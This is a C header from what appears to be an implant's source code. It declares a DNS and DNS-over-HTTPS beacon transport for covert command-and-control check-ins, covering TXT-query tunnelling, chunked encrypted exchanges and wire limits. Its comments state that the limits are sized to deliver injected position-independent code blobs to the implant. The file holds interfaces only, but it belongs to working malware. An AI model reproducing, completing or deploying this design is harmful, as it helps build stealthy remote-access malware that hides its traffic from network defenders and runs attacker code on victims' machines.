#ifndef IMPLANT_DNS_H
#define IMPLANT_DNS_H

#include "transport.h"

/*
 * DNS beacon transport: check-ins ride TXT queries under a baked-in zone
 * (wire contract in docs/protocol.md, "Transports"). Registered through
 * the transport vtable; main.c only ever calls it via transport_current().
 */
extern const implant_transport transport_dns;

/* ---- shared exchange engine (dns.c) ----
 *
 * The DNS envelope exchange - profile shaping (mapping/crypt/encoding),
 * chunking, the qtypes fallback walk, progress reporting, reassembly
 * validation and the final decode - is transport-agnostic: the UDP beacon
 * (dns.c) and the DoH beacon (doh.c, RFC 8484 over WinHTTP) both ride it.
 * A transport supplies one query/response round via dns_io and calls
 * dns_exchange with the raw check-in body.
 */

/* ---- wire limits (must match server/src/dns.cr) ---- */
#define DNS_MAX_REQUEST      8192   /* raw request body bytes, one exchange */
/* Raw response-body cap for one exchange. Sized so the largest dispatched
 * task fits a SINGLE exchange: an inject task carries the whole PIC blob
 * (~60 KB) as one raw TK_DATA record. The fetch phase streams any size in
 * DNS_CHUNK_CUR chunks anyway - the cap only bounds what one exchange may
 * accumulate (memory + query count). Keep in sync with server/src/dns.cr. */
#define DNS_MAX_RESPONSE     (128 * 1024)

/* One query/response round of an exchange, supplied by the transport: send
 * one fully-built DNS query datagram (*query, *query_len bytes) and return
 * its reply's chars APPENDED to *chars_out. Returns the appended char count
 * (>0), 0 for an empty reply (ACK / end marker), -1 on failure. */
typedef int (*dns_query_fn)(void *ctx, const unsigned char *query,
                            size_t query_len, strbuf *chars_out);

/* The engine's I/O + logging knobs. tag prefixes every debug line ("dns" /
 * "doh"); dest names the endpoint in the exchange-start line. drain
 * discards replies still in flight after a reassembly mismatch (the UDP
 * beacon's stale datagrams; NULL for transports whose rounds are discrete
 * request/response exchanges - nothing can be "in flight" there). */
typedef struct {
    const char *tag;
    const char *dest;
    dns_query_fn send_query;
    void (*drain)(void *ctx);
    void *ctx;
} dns_io;

/* Runs one full check-in exchange over *io*: shapes *body* (profile
 * mapping -> crypt -> envelope encoding), uploads it in DNS_CHUNK_CUR-char
 * chunks with the profile's qtype fallback, fetches the server's response
 * chunks until a short/empty one, validates the reassembly against the
 * frame header and decrypts the result into *resp (status 200 on success).
 * tid is the DNS transaction id stamped into every query (the UDP beacon:
 * random; RFC 8484 DoH: 0). 0 on success, -1 on any exchange failure. */
int dns_exchange(const implant_config *cfg, unsigned tid, const dns_io *io,
                 const void *body, size_t body_len, transport_response *resp);

/* Parses one DNS reply datagram into *out (NUL-terminated, truncated to
 * cap-1): the public face of dns.c's reply parser for the DoH sender.
 * Returns the char count, 0 for an empty reply (ACK / end marker), -1 when
 * *msg* is not a matching response. */
int dns_parse_reply(const unsigned char *msg, size_t len, unsigned short tid,
                    char *out, size_t cap);

#endif /* IMPLANT_DNS_H */
